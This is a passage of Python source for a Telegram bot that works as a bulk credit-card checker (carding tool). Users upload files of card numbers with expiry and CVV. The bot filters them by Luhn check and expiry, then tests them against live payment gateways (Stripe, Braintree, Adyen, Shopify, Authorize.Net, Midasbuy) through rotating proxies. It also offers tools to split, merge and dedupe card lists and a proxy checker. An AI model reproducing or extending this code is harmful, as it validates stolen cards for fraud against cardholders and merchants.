                with open('proxy.txt', 'w', encoding='utf-8') as f:
                    f.write("\n".join(merged))
                added = len(merged) - len(existing)
                total = len(merged)
                bot.reply_to(
                    message,
                    premium_emoji(
                        f"✅ <b>تم إضافة {added} بروكسي جديد</b>\n"
                        f"📊 المجموع: <b>{total}</b>\n"
                        f"📁 الملف: <code>proxy.txt</code>"
                    ),
                    parse_mode="HTML"
                )
            else:
                # المستخدم العادي: نحفظ في ملفه الخاص
                added = save_user_proxies(user_id, "\n".join(lines))
                bot.reply_to(
                    message,
                    premium_emoji(
                        f"✅ <b>تم حفظ {added} بروكسي بنجاح</b>\n"
                        f"📁 ملفك: <code>user_proxies/{user_id}.txt</code>\n\n"
                        f"هيتم استخدامهم في كل البوابات."
                    ),
                    parse_mode="HTML"
                )
            settings_state.pop(user_id, None)
        except Exception as e:
            logging.error(f"Error handling proxy document: {e}")
            bot.reply_to(message, premium_emoji(f"❌ فشل قراءة الملف: {str(e)[:100]}"))
        return

    if file_name.endswith('.txt'):
        if not check_membership(user_id, message.chat.id):
            return

        # ── File must contain cards, otherwise skip (applies to everyone) ──
        if True:
            try:
                file_info = bot.get_file(message.document.file_id)
                raw = bot.download_file(file_info.file_path)
                try:
                    content = raw.decode('utf-8')
                except UnicodeDecodeError:
                    content = raw.decode('latin-1')

                cards_found = parse_card_formats(content, apply_luhn=True)
                if not cards_found:
                    bot.reply_to(
                        message,
                        premium_emoji(
                            "❌ <b>No valid cards found in this file.</b>\n\n"
                            "The file must contain cards in this format:\n"
                            "<code>cc|mm|yy|cvv</code>"
                        ),
                        parse_mode='HTML'
                    )
                    return
            except Exception as e:
                logging.error(f"Card check failed: {e}")
                bot.reply_to(message, premium_emoji("❌ Failed to read the file."))
                return

        if not hasattr(bot, 'temp_files'):
            bot.temp_files = {}
        bot.temp_files[message.message_id] = {
            'file_id': message.document.file_id,
            'file_name': file_name,
            'user_id': user_id,
            'chat_id': message.chat.id,
            'message': message,
        }
        fork_msg = bot.reply_to(
            message,
            premium_emoji(
                f"📁 <b>{file_name}</b>\n\n"
                f"Choose an option:\n\n"
                f"💳 <b>Check Card</b> — check cards via a gateway\n"
                f"🧰 <b>Combo Tools</b> — split / shuffle / extract / dedup / merge / count"
            ),
            reply_markup=_txt_fork_kb(message.message_id),
            parse_mode='HTML'
        )
        bot.temp_files[message.message_id]['prompt_msg_id'] = fork_msg.message_id
        return
        # ── everything below this line never runs in the .txt branch ──
        markup = types.InlineKeyboardMarkup(row_width=2)
        btn1 = types.InlineKeyboardButton("Stripe AUTH", callback_data=f"gateway_choice_mejor_{message.message_id}", style="success", icon_custom_emoji_id="5472250091332993630")
        btn2 = types.InlineKeyboardButton("Stripe Charge 1$", callback_data=f"gateway_choice_charge_{message.message_id}", style="success", icon_custom_emoji_id="6172325362534451286")
        btn3 = types.InlineKeyboardButton("Braintree Auth (AVS)", callback_data=f"gateway_choice_charity_{message.message_id}", style="success", icon_custom_emoji_id="5890854405913188093")
        btn4 = types.InlineKeyboardButton("MONTANA 1$", callback_data=f"gateway_choice_montana_{message.message_id}", style="success", icon_custom_emoji_id="5357361983907700546")
        btn5 = types.InlineKeyboardButton("Shopify", callback_data=f"gateway_choice_shopify_{message.message_id}", style="success", icon_custom_emoji_id="6321225560789877992")
        btn6 = types.InlineKeyboardButton("Adyen 13$", callback_data=f"gateway_choice_adyen_{message.message_id}", style="success", icon_custom_emoji_id="5188481279963715781")
        btn7 = types.InlineKeyboardButton("Braintree VBV", callback_data=f"gateway_choice_vbv_{message.message_id}", style="success", icon_custom_emoji_id="5219672809936006424")
        btn8 = types.InlineKeyboardButton("Authorize.Net", callback_data=f"gateway_choice_authnet_{message.message_id}", style="success", icon_custom_emoji_id="5472250091332993630")
        btn9 = types.InlineKeyboardButton("Braintree $1 💸", callback_data=f"gateway_choice_bt_{message.message_id}", style="success", icon_custom_emoji_id="5472030678633684592")
        btn10 = types.InlineKeyboardButton("Stripe $2 💸", callback_data=f"gateway_choice_st2_{message.message_id}", style="success", icon_custom_emoji_id="5472030678633684592")
        btn11 = types.InlineKeyboardButton("Midasbuy 🎮", callback_data=f"gateway_choice_midas_{message.message_id}", style="success", icon_custom_emoji_id="6321225560789877992")

        markup.add(btn1, btn2, btn3, btn4, btn5, btn6, btn7, btn8, btn9, btn10, btn11)

        if user_id == admin_id:
            btn_proxy = types.InlineKeyboardButton("Add & Check Proxies", callback_data=f"gateway_choice_proxycheck_{message.message_id}", style="primary", icon_custom_emoji_id="5447410659077661506")
            markup.add(btn_proxy)
        
        prompt_msg = bot.reply_to(message, "اختر البوابة التي تريد استخدامها لفحص البطاقات (أو خيار البروكسي للأدمن):", reply_markup=markup)
        if not hasattr(bot, 'temp_files'):
            bot.temp_files = {}
        bot.temp_files[message.message_id] = {
            'file_id': message.document.file_id,
            'file_name': file_name,
            'user_id': user_id,
            'chat_id': message.chat.id,
            'message': message,
            'prompt_msg_id': prompt_msg.message_id,
        }   
        
    elif file_name.endswith('.py') and user_id == admin_id:
        process_gateway_upload(message)
    else:
        bot.reply_to(message, premium_emoji("❌ نوع الملف غير مدعوم. يرجى رفع ملف .txt للبطاقات أو (للأدمن) ملف .py لإضافة بوابة جديدة."))

def process_gateway_upload(message):
    user_id = message.from_user.id
    if user_id != admin_id:
        bot.reply_to(message, premium_emoji("⛔ هذا الخصر متاح فقط للأدمن."))
        return
    try:
        file_info = bot.get_file(message.document.file_id)
        downloaded_file = bot.download_file(file_info.file_path)
        folder = 'user_gateways'
        if not os.path.exists(folder):
            os.makedirs(folder)
        file_name = message.document.file_name
        file_path = os.path.join(folder, file_name)
        counter = 1
        while os.path.exists(file_path):
            name, ext = os.path.splitext(file_name)
            file_path = os.path.join(folder, f"{name}_{counter}{ext}")
            counter += 1
        with open(file_path, 'wb') as f:
            f.write(downloaded_file)
        reload_dynamic_gateways()
        bot.reply_to(message, premium_emoji(f"✅ تمت إضافة البوابة الجديدة بنجاح: {os.path.basename(file_path)}\nأصبحت الآن جزءاً من سلسلة mejor Charge."))
    except Exception as e:
        logging.error(f"Error adding gateway: {e}")
        bot.reply_to(message, premium_emoji(f"❌ فشل إضافة البوابة: {str(e)}"))

@bot.message_handler(func=lambda m: (
    m.from_user.id in settings_state and
    settings_state[m.from_user.id].get("mode") == "mdset_openid" and
    m.text and not m.text.startswith("/")
))
def mdset_openid_input(message):
    user_id = message.from_user.id
    st = settings_state.get(user_id, {})
    text = message.text.strip()
    bot_prompt_id = st.get("bot_prompt_msg_id")

    if re.match(r'^\d+$', text):
        openid, zoneid = text, "1"
    elif re.match(r'^\d+\s*[|/\s]\s*\d+$', text):
        parts = re.split(r'[|/\s]+', text)
        openid, zoneid = parts[0], parts[1]
    else:
        reply = bot.send_message(message.chat.id, premium_emoji(
            "❌ Invalid format. Send it like this:\n<code>52318366297</code>"
        ), parse_mode='HTML')
        _auto_delete_pair(message.chat.id, message.message_id, bot_prompt_id, 30)
        _auto_delete_msg(message.chat.id, reply.message_id, 30)
        return

    # ✨ امسح رسالة اليوزر + البرومبت فوراً (قبل lookup)
    prompt_chat_id = st.get("bot_prompt_chat_id") or message.chat.id
    for cid, mid in ((message.chat.id, message.message_id),
                     (prompt_chat_id, bot_prompt_id)):
        if mid:
            try:
                bot.delete_message(cid, mid)
            except Exception as e:
                logging.warning(f"[mdset] delete msg {mid} failed: {e}")
    cur = get_user_midas_player(user_id) or {}
    region = cur.get("region", "eg")
    currency = cur.get("currency") or _MIDAS_COUNTRY_MAP.get(region, ("", "", "USD"))[2]

    wait = bot.send_message(message.chat.id, premium_emoji(
        "⏳ <b>Fetching player name...</b>"
    ), parse_mode='HTML')

    def _lookup_and_save():
        name = ""
        try:
            proxies = get_gateway_proxies(user_id, 'midasbuy')
            proxy = random.choice(proxies) if proxies else None
            name = midas_lookup_player(openid, zoneid, region, proxy_str=proxy)
        except Exception as e:
            logging.warning(f"[mdset] lookup failed: {e}")

        try:
            bot.delete_message(message.chat.id, wait.message_id)
        except Exception:
            pass

        if not name:
            settings_state.pop(user_id, None)
            reply = bot.send_message(message.chat.id, premium_emoji(
                "❌ <b>Couldn't fetch player name.</b>\n\n"
                "Make sure <code>openid</code> and <code>zoneid</code> are correct "
                "and the region matches. Then retry with <code>/mdset</code>.\n\n"
                f"<i>openid: {openid} | zoneid: {zoneid}</i>"
            ), parse_mode='HTML')
            _auto_delete_msg(message.chat.id, reply.message_id, 30)
            return

        try:
            set_user_midas_player(user_id, openid, zoneid, region=region,
                                  currency=currency, username=name)
        except Exception as e:
            logging.error(f"[mdset] save failed: {e}")
            reply = bot.send_message(message.chat.id, premium_emoji(f"❌ Save failed: {e}"))
            _auto_delete_pair(message.chat.id, message.message_id, bot_prompt_id, 30)
            _auto_delete_msg(message.chat.id, reply.message_id, 30)
            return

        settings_state.pop(user_id, None)
        c = _MIDAS_COUNTRY_MAP.get(region, MIDAS_COUNTRIES[0])
        reply = bot.send_message(message.chat.id, premium_emoji(
            "✅ <b>Player saved</b>\n\n"
            f"🎮 Player: <code>{name}</code>\n"
            f"🆔 openid: <code>{openid}</code>\n"
            f"🎯 zoneid: <code>{zoneid}</code>\n"
            f"🌍 region: {c[1]} <code>{region.upper()}</code>\n"
            f"💵 currency: <code>{currency}</code>\n\n"
            "Now send <code>/md CARD</code> to check."
        ), parse_mode='HTML')
        _auto_delete_pair(message.chat.id, message.message_id, bot_prompt_id, 30)
        _auto_delete_msg(message.chat.id, reply.message_id, 30)

    threading.Thread(target=_lookup_and_save, daemon=True).start()

@bot.callback_query_handler(func=lambda call: call.data.startswith("txtfork_"))
def handle_txt_fork(call):
    try:
        _, kind, fid = call.data.split("_", 2)
        fid_msg_id = int(fid)
    except Exception:
        bot.answer_callback_query(call.id, "❌ Invalid data")
        return
    data = (getattr(bot, 'temp_files', {}) or {}).get(fid_msg_id)
    if not data or data.get('user_id') != call.from_user.id:
        bot.answer_callback_query(call.id, "انتهت صلاحية الملف. ارفعه تاني.", show_alert=True)
        return
    try:
        bot.edit_message_reply_markup(call.message.chat.id, call.message.message_id, reply_markup=None)
    except Exception:
        pass
    if kind == "check":
        try:
            bot.edit_message_text(
                chat_id=call.message.chat.id, message_id=call.message.message_id,
                text=premium_emoji("💳 <b>Choose a gateway:</b>"),
                reply_markup=_gateway_kb_from_fid(fid_msg_id),
                parse_mode='HTML')
        except Exception:
            bot.send_message(call.message.chat.id, premium_emoji("💳 <b>Choose a gateway:</b>"),
                             reply_markup=_gateway_kb_from_fid(fid_msg_id), parse_mode='HTML')
        bot.answer_callback_query(call.id, "Check Card")
    else:
        try:
            bot.edit_message_text(
                chat_id=call.message.chat.id, message_id=call.message.message_id,
                text=premium_emoji(f"🧰 <b>Combo Tools</b>\n📁 <b>{data.get('file_name','file.txt')}</b>\n\nChoose an operation:"),
                reply_markup=_combo_menu_kb(fid_msg_id),
                parse_mode='HTML')
        except Exception:
            bot.send_message(call.message.chat.id,
                             premium_emoji(f"🧰 <b>Combo Tools</b>\n📁 <b>{data.get('file_name','file.txt')}</b>\n\nChoose an operation:"),
                             reply_markup=_combo_menu_kb(fid_msg_id), parse_mode='HTML')
        bot.answer_callback_query(call.id, "Combo Tools")


@bot.callback_query_handler(func=lambda call: call.data.startswith("combo_") and call.data.count("_") >= 2)
def handle_combo_action(call):
    _combo_cleanup()
    try:
        _, op, fid = call.data.split("_", 2)
        fid_msg_id = int(fid)
    except Exception:
        bot.answer_callback_query(call.id, "❌ Invalid data")
        return
    data = (getattr(bot, 'temp_files', {}) or {}).get(fid_msg_id)
    if not data or data.get('user_id') != call.from_user.id:
        bot.answer_callback_query(call.id, "File expired. Upload it again.", show_alert=True)
        return
    bot.answer_callback_query(call.id)
    uid = call.from_user.id
    chat_id = call.message.chat.id

    if op in ("shuffle", "dedup", "count", "clean"):
        try:
            f = bot.get_file(data['file_id'])
            raw = bot.download_file(f.file_path)
            try: content = raw.decode('utf-8')
            except UnicodeDecodeError: content = raw.decode('latin-1')
        except Exception as e:
            bot.send_message(chat_id, premium_emoji(f"❌ Failed to download file: {str(e)[:80]}"))
            return
        lines = [l.strip() for l in content.splitlines() if l.strip()]
        if not lines:
            bot.send_message(chat_id, premium_emoji("⚠️ File is empty."))
            return
        if op == "count":
            bot.send_message(chat_id, premium_emoji(f"📊 <b>Total lines:</b> {len(lines)}"), parse_mode='HTML')
            return
        if op == "clean":
            from datetime import datetime as _dt
            now = _dt.now()
            bad_format = 0
            expired = 0
            kept = []
            for raw_line in lines:
                parts = raw_line.replace('/', '|').replace(':', '|').split('|')
                parts = [p.strip() for p in parts if p.strip() != '']
                if len(parts) < 4:
                    bad_format += 1
                    continue
                cc, mm, yy = parts[0], parts[1], parts[2]
                if not (cc.isdigit() and mm.isdigit() and yy.isdigit()):
                    bad_format += 1
                    continue
                if len(cc) < 13 or len(cc) > 19:
                    bad_format += 1
                    continue
                try:
                    mm_int = int(mm)
                    yy_int = int(yy)
                    if len(yy) == 2:
                        yy_int += 2000
                    if not (1 <= mm_int <= 12):
                        bad_format += 1
                        continue
                    # expired = month/year already passed this month
                    if (yy_int, mm_int) < (now.year, now.month):
                        expired += 1
                        continue
                except Exception:
                    bad_format += 1
                    continue
                kept.append(raw_line)

            if not kept:
                bot.send_message(chat_id, premium_emoji(
                    f"🧹 <b>Clean</b>\n\n"
                    f"⚠️ No valid lines found.\n"
                    f"❌ Bad format: {bad_format}\n"
                    f"⏳ Expired: {expired}"), parse_mode='HTML')
                return

            body = "\n".join(kept) + "\n"
            from io import BytesIO
            bot.send_document(chat_id,
                (f"clean_{data['file_name']}", BytesIO(body.encode('utf-8'))),
                caption=premium_emoji(
                    f"🧹 <b>Clean Result</b>\n\n"
                    f"✅ Kept: <b>{len(kept)}</b>\n"
                    f"❌ Bad format: <b>{bad_format}</b>\n"
                    f"⏳ Expired: <b>{expired}</b>\n"
                    f"📥 Before: {len(lines)} → After: {len(kept)}"),
                parse_mode='HTML')
            return

        if op == "shuffle":
            random.shuffle(lines); out = "\n".join(lines) + "\n"
            cap = "🔀 Lines shuffled."; name = f"shuffled_{data['file_name']}"
        else:
            seen = set(); uniq = [x for x in lines if not (x in seen or seen.add(x))]
            out = "\n".join(uniq) + "\n"
            cap = f"✨ Duplicates removed.\nBefore: {len(lines)} | After: {len(uniq)}"
            name = f"clean_{data['file_name']}"
        from io import BytesIO
        bot.send_document(chat_id, (name, BytesIO(out.encode('utf-8'))),
                          caption=premium_emoji(cap), parse_mode='HTML')
        return

    with combo_pending_lock:
        st = {'action': op, 'data': data, 'ts': time.time()}
        combo_pending[uid] = st

    if op == "split":
        prompt = "🔢 How many lines per file? (send a number only):"
    elif op == "extract":
        prompt = "🔤 Send the keyword/number to extract matching lines:"
    elif op == "merge":
        try:
            f = bot.get_file(data['file_id'])
            raw = bot.download_file(f.file_path)
            try: content = raw.decode('utf-8')
            except UnicodeDecodeError: content = raw.decode('latin-1')
            with combo_pending_lock:
                combo_pending[uid]['lines'] = [l.strip() for l in content.splitlines() if l.strip()]
                combo_pending[uid]['file_name'] = data['file_name']
        except Exception as e:
            bot.send_message(chat_id, premium_emoji(f"❌ Download failed: {str(e)[:80]}"))
            return
        prompt = ("📥 Send the other .txt files to merge — each one is appended.\n"
                  "Press ✅ when done.\n\n"
                  "📊 Current: 0 lines")
    else:
        return
    bot.send_message(chat_id, premium_emoji(prompt), parse_mode='HTML')


@bot.message_handler(func=lambda m: m.from_user.id in combo_pending
                     and combo_pending[m.from_user.id]['action'] in ('split', 'extract')
                     and m.text and not m.text.startswith('/'))
def combo_handle_text(message):
    uid = message.from_user.id
    with combo_pending_lock:
        st = combo_pending.get(uid)
    if not st:
        return
    txt = message.text.strip()

    if st['action'] == 'split':
        if not txt.isdigit() or int(txt) <= 0:
            bot.reply_to(message, premium_emoji("⚠️ Send a valid number greater than 0."))
            return
        size = int(txt)
        data = st['data']
        with combo_pending_lock:
            combo_pending.pop(uid, None)
        try:
            f = bot.get_file(data['file_id'])
            raw = bot.download_file(f.file_path)
            try: content = raw.decode('utf-8')
            except UnicodeDecodeError: content = raw.decode('latin-1')
        except Exception as e:
            bot.reply_to(message, premium_emoji(f"❌ Failed to download file: {str(e)[:80]}"))
            return
        lines = [l.strip() for l in content.splitlines() if l.strip()]
        if not lines:
            bot.reply_to(message, premium_emoji("⚠️ File is empty."))
            return
        chunks = [lines[i:i+size] for i in range(0, len(lines), size)]
        bot.reply_to(message, premium_emoji(f"🔄 Splitting {len(lines)} lines into {len(chunks)} file(s)..."), parse_mode='HTML')
        from io import BytesIO
        for i, ch in enumerate(chunks, 1):
            body = "\n".join(ch) + "\n"
            bot.send_document(message.chat.id, (f"part_{i}_{data['file_name']}", BytesIO(body.encode('utf-8'))),
                              caption=f"📂 Part {i} — {len(ch)} lines")
        return

    if st['action'] == 'extract':
        if not txt:
            return
        data = st['data']
        with combo_pending_lock:
            combo_pending.pop(uid, None)
        try:
            f = bot.get_file(data['file_id'])
            raw = bot.download_file(f.file_path)
            try: content = raw.decode('utf-8')
            except UnicodeDecodeError: content = raw.decode('latin-1')
        except Exception as e:
            bot.reply_to(message, premium_emoji(f"❌ Failed to download file: {str(e)[:80]}"))
            return
        lines = [l.strip() for l in content.splitlines() if l.strip()]
        matched = [l for l in lines if txt in l]
        if not matched:
            bot.reply_to(message, premium_emoji(f"⚠️ No lines matched: <code>{txt}</code>"), parse_mode='HTML')
            return
        body = "\n".join(matched) + "\n"
        from io import BytesIO
        bot.send_document(message.chat.id, (f"extracted_{data['file_name']}", BytesIO(body.encode('utf-8'))),
                          caption=premium_emoji(f"🔍 Extracted {len(matched)} line(s) matching <code>{txt}</code>"), parse_mode='HTML')
        return


@bot.message_handler(func=lambda m: m.from_user.id in combo_pending
                     and combo_pending[m.from_user.id]['action'] == 'merge'
                     and m.document and m.document.file_name and m.document.file_name.lower().endswith('.txt'))
def combo_merge_file(message):
    uid = message.from_user.id
    with combo_pending_lock:
        st = combo_pending.get(uid)
    if not st:
        return
    try:
        f = bot.get_file(message.document.file_id)
        raw = bot.download_file(f.file_path)
        try: content = raw.decode('utf-8')
        except UnicodeDecodeError: content = raw.decode('latin-1')
    except Exception as e:
        bot.reply_to(message, premium_emoji(f"❌ Download failed: {str(e)[:80]}"))
        return
    lines = [l.strip() for l in content.splitlines() if l.strip()]
    with combo_pending_lock:
        combo_pending[uid]['lines'].extend(lines)
        total = len(combo_pending[uid]['lines'])
    kb = types.InlineKeyboardMarkup().add(
        types.InlineKeyboardButton("✅ Finish Merge", callback_data=f"combo_merge_done_{uid}", style="success"))
    bot.reply_to(message, premium_emoji(
        f"📥 File received (+{len(lines)} lines).\n"
        f"📊 Total: <b>{total}</b> lines\n\n"
        f"Send more or press ✅"), reply_markup=kb, parse_mode='HTML')


@bot.callback_query_handler(func=lambda call: call.data.startswith("combo_merge_done_"))
def combo_merge_done(call):
    uid = call.from_user.id
    with combo_pending_lock:
        st = combo_pending.pop(uid, None)
    if not st or st.get('action') != 'merge':
        bot.answer_callback_query(call.id, "No files to merge.", show_alert=True)
        return
    lines = st.get('lines') or []
    if not lines:
        bot.answer_callback_query(call.id, "No lines.", show_alert=True)
        return
    body = "\n".join(lines) + "\n"
    from io import BytesIO
    bot.send_document(call.message.chat.id,
                      (f"merged_{st.get('file_name','file.txt')}", BytesIO(body.encode('utf-8'))),
                      caption=premium_emoji(f"✅ Merged — {len(lines)} lines"),
                      parse_mode='HTML')
    bot.answer_callback_query(call.id, "Merged")
    return

@bot.callback_query_handler(func=lambda call: call.data.startswith("gateway_choice_"))
def handle_gateway_choice(call):
    try:
        parts = call.data.split('_')
        # gateway_type = everything between "gateway_choice_" and the trailing fid
        # handles both "mejor" and "bt_612" (with underscores)
        gateway_type = '_'.join(parts[2:-1])
        original_msg_id = int(parts[-1])
        
        if not hasattr(bot, 'temp_files') or original_msg_id not in bot.temp_files:
            try:
                bot.answer_callback_query(call.id, "File expired. Please re-upload.", show_alert=True)
            except Exception:
                pass
            return
        
        # ✅ single answer — only after verifying the file exists
        try:
            bot.answer_callback_query(call.id)
        except Exception as _cb_err:
            logging.debug(f"[callback] answer failed: {_cb_err}")
        
        file_data = bot.temp_files[original_msg_id]
        user_id = file_data['user_id']
        if call.from_user.id != user_id:
            bot.answer_callback_query(call.id, "هذا الملف ليس ملكك!", show_alert=True)
            return
        
        file_id = file_data['file_id']
        file_info = bot.get_file(file_id)
        downloaded_file = bot.download_file(file_info.file_path)
        
        try:
            file_content = downloaded_file.decode('utf-8')
        except UnicodeDecodeError:
            file_content = downloaded_file.decode('latin-1')
        
        if gateway_type != 'proxycheck':
            cards_to_check = parse_card_formats(file_content, apply_luhn=True)
            if not cards_to_check:
                bot.answer_callback_query(call.id, "لم يتم العثور على بطاقات صالحة في الملف.", show_alert=True)
                return
        else:
            cards_to_check = []
            
        try:
            prompt_msg_id = file_data.get('prompt_msg_id')
            if prompt_msg_id:
                bot.delete_message(call.message.chat.id, prompt_msg_id)
        except Exception:
            pass

        del bot.temp_files[original_msg_id]
        
        if gateway_type == 'mejor':
            if not hasattr(bot, 'stripe_choice_pending'):
                bot.stripe_choice_pending = {}
            temp_key = f"{int(time.time())}{random.randint(100, 999)}"
            bot.stripe_choice_pending[temp_key] = {
                'cards': cards_to_check,
                'chat_id': call.message.chat.id,
                'user_id': user_id,
                'message': call.message,
            }
            markup = types.InlineKeyboardMarkup(row_width=2)
            markup.add(
                types.InlineKeyboardButton("🔀 4 بوابات (عشوائي)", callback_data=f"stripe_choice:multi:{user_id}:{temp_key}", style="success"),
                types.InlineKeyboardButton("💳 Magazine فقط", callback_data=f"stripe_choice:mag:{user_id}:{temp_key}", style="primary"),
            )
            bot.send_message(
                call.message.chat.id,
                premium_emoji(
                    f"📁 <b>{len(cards_to_check)} cards loaded</b>\n\n"
                    f"⚙️ <b>اختار بوابة Stripe Auth:</b>\n\n"
                    f"🔀 <b>4 بوابات</b> — عشوائي\n"
                ),
                reply_markup=markup,
                parse_mode='HTML'
            )
            bot.answer_callback_query(call.id, "اختار بوابة")
            return
        
        elif gateway_type == 'vbv':
            if not hasattr(bot, 'vbv_pending'):
                bot.vbv_pending = {}
            temp_key = f"{int(time.time())}{random.randint(100, 999)}"
            bot.vbv_pending[temp_key] = {
                'cards': cards_to_check,
                'chat_id': call.message.chat.id,
                'user_id': user_id,
                'message': call.message,
            }
            markup = types.InlineKeyboardMarkup(row_width=2)
            markup.add(
                types.InlineKeyboardButton("✅ PASSED فقط", callback_data=f"vbv_filter:passed:{user_id}:{temp_key}", style="success"),
                types.InlineKeyboardButton("🔐 OTP فقط", callback_data=f"vbv_filter:otp:{user_id}:{temp_key}", style="primary"),
            )
            bot.send_message(
                call.message.chat.id,
                premium_emoji(
                    f"📁 <b>{len(cards_to_check)} cards loaded</b>\n\n"
                    f"⚙️ <b>اختار نوع النتيجة المطلوبة:</b>\n\n"
                    f"✅ <b>PASSED</b>\n"
                    f"🔐 <b>OTP</b>"
                ),
                reply_markup=markup,
                parse_mode='HTML'
            )
            bot.answer_callback_query(call.id, "اختار نوع النتيجة")
            return
        
        elif gateway_type == 'proxycheck':
            bot.answer_callback_query(call.id, "جاري فحص وإضافة البروكسيات...")
            lines = file_content.splitlines()
            # dedup uploaded list
            seen = set()
            proxies = []
            for l in lines:
                s = l.strip()
                if s and s not in seen:
                    seen.add(s)
                    proxies.append(s)
            if not proxies:
                bot.send_message(call.message.chat.id, "❌ الملف فارغ.")
                return

            total = len(proxies)
            msg = bot.send_message(
                call.message.chat.id,
                premium_emoji(f"🚀 Checking {total} proxies...\n⏳ 0/{total}")
            )

            # --deep support: message text/caption يحمل --deep → shopi fallback
            _ctx_text = (getattr(call.message, "caption", "") or
                         getattr(call.message, "text", "") or "")
            deep_mode = "--deep" in _ctx_text or "--shopi" in _ctx_text

            from gates.midas.proxy_check import check_many
            from gates.shopify.shopi import load_proxies

            alive_res, dead_res = [], []
            done = 0
            last_edit = 0

            for res in check_many(proxies, workers=20,
                                  try_socks5=True, shopi_fallback=False):
                done += 1
                (alive_res if res["ok"] else dead_res).append(res)

                now = time.time()
                if now - last_edit > 2 or done == total:
                    try:
                        bot.edit_message_text(
                            chat_id=call.message.chat.id,
                            message_id=msg.message_id,
                            text=premium_emoji(
                                f"🔍 Checking {total} proxies...\n"
                                f"⏳ {done}/{total} ({int(done/total*100)}%)\n"
                                f"✅ {len(alive_res)} | ❌ {len(dead_res)}"
                            )
                        )
                    except Exception:
                        pass
                    last_edit = now

            # optional shopi second-opinion for TCP-alive-but-ipify-failed
            if deep_mode:
                candidates = [r["proxy"] for r in dead_res if r["tcp_ok"]]
                if candidates:
                    try:
                        from gates.shopify.shopi import test_proxies_batch
                        batch = test_proxies_batch(candidates, workers=10, timeout=12)
                    except Exception as e:
                        logging.error(f"[proxy_add] shopi batch failed: {e}")
                        batch = []

                    still_dead = []
                    for r in dead_res:
                        if not r["tcp_ok"]:
                            still_dead.append(r)
                            continue
                        found = next((b for b in batch if b["proxy"] == r["proxy"]), None)
                        if found and found["status"] == "alive":
                            r.update(ok=True, scheme="shopi", via="shopi",
                                     ip="(shopi)",
                                     latency_ms=found.get("latency_ms", 0),
                                     error="")
                            alive_res.append(r)
                        else:
                            r["error"] = f"shopi: {(found or {}).get('reason', '')[:40]}"
                            still_dead.append(r)
                    dead_res = still_dead

            # merge with existing proxy.txt (dedup + atomic)
            added = 0
            merged_total = 0
            if alive_res:
                try:
                    existing = load_proxies(force_reload=True) or []
                    alive_strs = [r["proxy"] for r in alive_res]
                    merged = list(dict.fromkeys(existing + alive_strs))
                    added = len(merged) - len(existing)
                    merged_total = len(merged)
                    tmp = "proxy.txt.tmp"
                    with open(tmp, "w", encoding="utf-8") as f:
                        for p in merged:
                            f.write(p + "\n")
                    os.replace(tmp, "proxy.txt")
                    load_proxies(force_reload=True)
                except Exception as e:
                    logging.error(f"[proxy_add] write failed: {e}")

            # build report
            schemes = {}
            for r in alive_res:
                k = r.get("via") or r.get("scheme") or "?"
                schemes[k] = schemes.get(k, 0) + 1
            scheme_str = " ".join(f"{k}:{v}" for k, v in schemes.items()) or "—"

            dead_reasons = {}
            for r in dead_res[:300]:
                k = (r.get("error") or "unknown")[:30]
                dead_reasons[k] = dead_reasons.get(k, 0) + 1
            reasons_str = "\n".join(
                f"  • {k} × {v}"
                for k, v in sorted(dead_reasons.items(), key=lambda x: -x[1])[:4]
            )

            if alive_res:
                report = (
                    f"✅ <b>Proxy check done</b>\n"
                    f"━━━━━━━━━━━━━━━━━━\n"
                    f"📤 Uploaded: <b>{total}</b>\n"
                    f"✅ Alive: <b>{len(alive_res)}</b>\n"
                    f"❌ Dead: <b>{len(dead_res)}</b>\n"
                    f"🔌 Schemes: <b>{scheme_str}</b>\n"
                )
                if reasons_str:
                    report += f"\n<b>Dead reasons:</b>\n{reasons_str}\n"
                report += (
                    f"━━━━━━━━━━━━━━━━━━\n"
                    f"💾 Added new: <b>{added}</b>\n"
                    f"📊 Total in proxy.txt: <b>{merged_total}</b>"
                )
            else:
                report = (
                    f"❌ <b>No working proxies found</b>\n"
                    f"━━━━━━━━━━━━━━━━━━\n"
                    f"📤 Checked: <b>{total}</b>\n"
                )
                if reasons_str:
                    report += f"\n<b>Reasons:</b>\n{reasons_str}"

            try:
                bot.edit_message_text(
                    chat_id=call.message.chat.id,
                    message_id=msg.message_id,
                    text=premium_emoji(report),
                    parse_mode='HTML'
                )
                time.sleep(8)
                bot.delete_message(call.message.chat.id, msg.message_id)
            except Exception:
                pass
            return
        
        elif gateway_type == 'midas':
            mode = get_user_midas_mode(user_id)
            player = get_user_midas_player(user_id)

            if mode == "txt":
                from gates.midas.pubg import load_players_txt
                n_txt = len(load_players_txt())
                if n_txt == 0:
                    bot.answer_callback_query(call.id,
                        "❌ player.txt فاضي أو غير موجود — ضيف IDs أو غيّر للـSingle من /mdset",
                        show_alert=True)
                    return
                _player_disp = f"rotate ({n_txt} IDs from player.txt)"
            else:
                if not player:
                    bot.answer_callback_query(call.id,
                        "❌ Set player first: /mdset", show_alert=True)
                    return
                _player_disp = player.get("username") or player["openid"]

            if not get_user_midas_account(user_id) and not is_midas_account_available():
                bot.answer_callback_query(call.id, "❌ No accounts — upload midas.txt or pin with /mdacc", show_alert=True)
                return
            if is_user_busy(user_id):
                bot.send_message(call.message.chat.id, "❌ لديك عملية فحص نشطة بالفعل.")
                return
            if len(cards_to_check) > 1000:
                cards_to_check = cards_to_check[:1000]
            if not require_proxies_or_warn(call.message.chat.id, user_id):
                bot.answer_callback_query(call.id, "محتاج بروكسيات أولاً")
                return
            checker = MidasChecker(bot, user_id, call.message)
            register_checker(user_id, checker)
            bot.send_message(call.message.chat.id, premium_emoji(
                f"🎮 <b>Midasbuy PUBG</b>\n"
                f"📁 Cards: <b>{len(cards_to_check)}</b>\n"
                f"🆔 Player: <code>{_player_disp}</code>\n"
                f"⏳ Setting up session..."), parse_mode='HTML')
            threading.Thread(target=checker.run, args=(cards_to_check,), daemon=True).start()
            bot.answer_callback_query(call.id, "✅ Midasbuy")
            return
        
        elif gateway_type == 'charge':
            max_cards = 10000; checker_class = StripeCharge; gateway_name = "Stripe Charge 1$ 🔥"
        elif gateway_type == 'montana':
            max_cards = 10000; checker_class = MontanaCardChecker; gateway_name = "💰MONTANA 1$💰"
        elif gateway_type == 'shopify':
            max_cards = 10000; checker_class = ShopiChecker; gateway_name = "🛍️Shopify🛍️"
        elif gateway_type == 'adyen':
            max_cards = 10000; checker_class = AdyenChecker; gateway_name = "🏧Adyen 13$🏧"
        elif gateway_type == 'smag':
            max_cards = 10000; checker_class = None; gateway_name = "💳Stripe Magazine💳"
        elif gateway_type == 'authnet':
            max_cards = 10000; checker_class = None; gateway_name = "💳 NMI $10 💳"
        elif gateway_type == 'bt':
